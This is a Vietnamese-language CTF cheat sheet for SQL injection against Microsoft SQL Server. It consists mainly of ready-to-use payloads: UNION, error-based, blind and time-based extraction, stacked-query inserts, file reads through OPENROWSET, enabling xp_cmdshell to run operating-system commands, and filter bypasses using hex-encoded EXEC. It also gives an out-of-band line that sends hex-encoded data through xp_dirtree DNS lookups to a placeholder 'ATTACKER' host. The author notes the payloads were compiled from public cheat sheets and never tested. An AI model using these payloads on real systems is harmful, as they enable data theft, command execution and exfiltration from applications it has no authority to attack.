# Microsoft SQL Server (MSSQL)

MSSQL hay đi cùng ứng dụng ASP.NET trên Windows, nhưng cũng chạy được trên Linux trong Docker. Trong CTF Web nó ít gặp hơn MySQL hay SQLite. Bù lại, khi đã gặp thì thường rất "đã": stacked queries chạy thoải mái, thông báo lỗi in dữ liệu rất rõ, và tài khoản quyền cao có thể chạy lệnh hệ điều hành bằng `xp_cmdshell`.

> **Chưa chạy thử.** Các payload trong trang được đối chiếu từ PayloadsAllTheThings và SQL injection cheat sheet của PortSwigger, nhưng chưa chạy trên máy chủ thật (image MSSQL nặng vài GB). Nếu bạn phát hiện chỗ nào sai, hãy góp ý nhé.

## Mục lục

- [Thông tin chung](#thông-tin-chung)
- [Liệt kê cơ sở dữ liệu, bảng, cột](#liệt-kê-cơ-sở-dữ-liệu-bảng-cột)
- [UNION mẫu](#union-mẫu)
- [Error-based](#error-based)
- [Blind](#blind)
- [Stacked queries](#stacked-queries)
- [Đọc tệp](#đọc-tệp)
- [Chạy lệnh](#chạy-lệnh)
- [Out-of-band](#out-of-band)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Bẫy hay gặp](#bẫy-hay-gặp)

## Thông tin chung

| Mục đích | Cú pháp |
|---|---|
| Comment | `--` (không cần dấu cách), `/* ... */` |
| Phiên bản | `@@version` |
| Người dùng | `SYSTEM_USER`, `USER_NAME()`, `SUSER_SNAME()` |
| Cơ sở dữ liệu hiện tại | `DB_NAME()` |
| Tên máy chủ | `@@SERVERNAME`, `HOST_NAME()` |
| Có phải sysadmin không | `IS_SRVROLEMEMBER('sysadmin')` trả về `1` hoặc `0` |
| Nối chuỗi | `'a'+'b'`, `CONCAT('a','b')` (từ bản 2012) |
| Cắt chuỗi, mã ký tự | `SUBSTRING(s,2,1)`, `ASCII('a')`, `UNICODE(N'a')`, `CHAR(97)` |
| Độ dài | `LEN(s)` (bỏ qua dấu cách cuối), `DATALENGTH(s)` (đếm byte) |
| Chuỗi không cần nháy | `CHAR(97)+CHAR(100)+...`, `CAST(0x61646d696e AS varchar)` (đều là `admin`) |
| Lấy một dòng | `SELECT TOP 1 ...`, `ORDER BY 1 OFFSET 1 ROWS FETCH NEXT 1 ROWS ONLY` (từ bản 2012) |
| Gộp nhiều dòng | `STRING_AGG(cot, ',')` (từ bản 2017), bản cũ hơn dùng `FOR XML PATH('')` |

Cơ sở dữ liệu có sẵn: `master`, `model`, `msdb`, `tempdb`.

## Liệt kê cơ sở dữ liệu, bảng, cột

```sql
SELECT STRING_AGG(name, ',') FROM sys.databases
SELECT STRING_AGG(name, ',') FROM sys.tables
SELECT STRING_AGG(table_name, ',') FROM information_schema.tables
SELECT STRING_AGG(column_name, ',') FROM information_schema.columns WHERE table_name='users'
SELECT STRING_AGG(name, ',') FROM sys.columns WHERE object_id=OBJECT_ID('users')
SELECT name FROM tenkhac..sysobjects WHERE xtype='U'       -- bảng của cơ sở dữ liệu tên "tenkhac"
```

Bản cũ không có `STRING_AGG` thì dùng `FOR XML PATH('')` để ghép các dòng thành một chuỗi:

```sql
SELECT name+',' FROM sys.tables FOR XML PATH('')
```

## UNION mẫu

MSSQL kiểm tra kiểu dữ liệu khá chặt, nên hãy bắt đầu bằng `NULL`:

```text
x' UNION SELECT NULL,NULL--
x' UNION SELECT @@version,NULL--
x' UNION SELECT STRING_AGG(username+':'+password, ','),NULL FROM users--
```

## Error-based

Ép một chuỗi sang số nguyên, MSSQL báo lỗi kèm nguyên văn chuỗi đó:

```text
x' AND 1=CONVERT(int,@@version)--
x' AND 1=CONVERT(int,(SELECT TOP 1 flag FROM flags))--
x' AND 1=CONVERT(int,(SELECT STRING_AGG(name,',') FROM sys.tables))--
x' AND 1=(SELECT TOP 1 flag FROM flags)--
```

Lỗi trả về có dạng: `Conversion failed when converting the varchar value 'FLAG{...}' to data type int.`

Câu cuối không cần `CONVERT`: khi so sánh số với chuỗi, MSSQL tự ép chuỗi sang số (kiểu `int` được ưu tiên hơn `varchar`), và báo lỗi y như trên. Rất tiện khi bộ lọc chặn chữ `CONVERT` hay `CAST`.

## Blind

**Kiểu đúng/sai:**

```text
Ao thun' AND ASCII(SUBSTRING((SELECT TOP 1 flag FROM flags),1,1))>69--
```

**Lỗi có điều kiện** (lỗi `Divide by zero error encountered` khi điều kiện đúng):

```text
Ao thun' AND 1=(SELECT CASE WHEN (1=1) THEN 1/0 ELSE 1 END)--
```

**Thời gian.** `WAITFOR` là một câu lệnh riêng, không nằm trong biểu thức được, nên cần stacked queries (mà MSSQL hầu như luôn có):

```text
x'; IF (1=1) WAITFOR DELAY '0:0:2'--
x'; IF (ASCII(SUBSTRING((SELECT TOP 1 flag FROM flags),1,1))>69) WAITFOR DELAY '0:0:2'--
```

## Stacked queries

Hầu hết thư viện kết nối tới MSSQL đều cho chạy nhiều câu lệnh một lần. Hơn nữa, T-SQL **không bắt buộc dấu `;`** giữa hai câu lệnh, nên bộ lọc chặn `;` vẫn bị vượt:

```text
x' WAITFOR DELAY '0:0:2'--
x' INSERT INTO users(username,password) VALUES ('toi','123')--
```

Câu truy vấn thành `... WHERE name='x' WAITFOR DELAY '0:0:2'--'`, MSSQL hiểu đây là hai câu lệnh nằm cạnh nhau.

## Đọc tệp

Cần quyền `ADMINISTER BULK OPERATIONS` (sysadmin có sẵn):

```sql
SELECT BulkColumn FROM OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_CLOB) AS x
SELECT BulkColumn FROM OPENROWSET(BULK '/flag.txt', SINGLE_CLOB) AS x          -- MSSQL chạy trên Linux
```

Ghép vào UNION:

```text
x' UNION SELECT (SELECT BulkColumn FROM OPENROWSET(BULK '/flag.txt', SINGLE_CLOB) AS x),NULL--
```

## Chạy lệnh

Kiểm tra quyền trước bằng `IS_SRVROLEMEMBER('sysadmin')`. Nếu là sysadmin, bật `xp_cmdshell` (mặc định bị tắt) rồi chạy lệnh:

```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

Kết quả của `xp_cmdshell` không hiện lên trang. Hãy đưa nó vào một bảng, rồi đọc lại bằng UNION hoặc error-based:

```sql
CREATE TABLE kq(dong nvarchar(4000)); INSERT INTO kq EXEC xp_cmdshell 'type C:\flag.txt';
```

```text
x' UNION SELECT STRING_AGG(dong,' | '),NULL FROM kq--
```

## Out-of-band

`xp_dirtree` liệt kê một thư mục, kể cả thư mục mạng dạng `\\máy\thư_mục`. Khi đó MSSQL phải tra DNS tên máy, nên bạn biết được request đã chạy. Thủ tục này thường dùng được cả với tài khoản quyền thấp:

```sql
EXEC master..xp_dirtree '\\ATTACKER\a'
```

Mang dữ liệu theo tên miền:

```sql
DECLARE @p varchar(1024); SET @p=(SELECT TOP 1 CONVERT(varchar(62), CAST(SUBSTRING(flag,1,31) AS varbinary(31)), 2) FROM flags); EXEC('master..xp_dirtree "//'+@p+'.ATTACKER/a"')
```

Dữ liệu được đổi sang hex (`CONVERT(..., 2)`) vì flag có các ký tự như `{`, `}` không hợp lệ trong tên miền. Mỗi nhãn tên miền dài tối đa 63 ký tự, nên mỗi lần chỉ lấy 31 byte (62 ký tự hex). Lấy đoạn tiếp theo bằng `SUBSTRING(flag,32,31)`.

## Vượt bộ lọc

| Bị chặn | Thay bằng |
|---|---|
| Dấu cách | `/**/`, `%09`, `%0a`, `%0d`, hoặc ngoặc vuông quanh tên: `SELECT[name]FROM[users]` |
| Dấu nháy | `CHAR(97)+CHAR(100)+...`, `CAST(0x61646d696e AS varchar)` |
| Dấu chấm phẩy | Bỏ luôn, T-SQL không bắt buộc |
| `CONVERT`, `CAST` | So sánh thẳng: `1=(SELECT TOP 1 flag FROM flags)` |
| Từ khoá trong câu lệnh | Mã hoá hex cả câu lệnh rồi chạy bằng `EXEC`, ví dụ bên dưới |

Chạy một câu lệnh đã được mã hoá hex. `0x57414954464f522044454c41592027303a303a3227` chính là `WAITFOR DELAY '0:0:2'`, bộ lọc không thấy được chữ nào:

```text
x'; DECLARE @s varchar(100)=0x57414954464f522044454c41592027303a303a3227; EXEC(@s)--
```

## Bẫy hay gặp

- **Dấu `+` trong URL là dấu cách.** Khi gửi `'a'+'b'` trong query string, hãy viết `%2b`, nếu không MSSQL nhận được `'a' 'b'` và báo lỗi.
- `+` vừa là nối chuỗi vừa là phép cộng: `'1'+1` cho ra `2` vì chuỗi bị ép sang số.
- Không có `LIMIT`, dùng `TOP` hoặc `OFFSET ... FETCH`.
- So sánh chuỗi mặc định không phân biệt hoa thường và bỏ qua dấu cách cuối: `'admin'='ADMIN  '` là đúng.
- `LEN()` không đếm dấu cách cuối, cần đếm chính xác thì dùng `DATALENGTH()`.
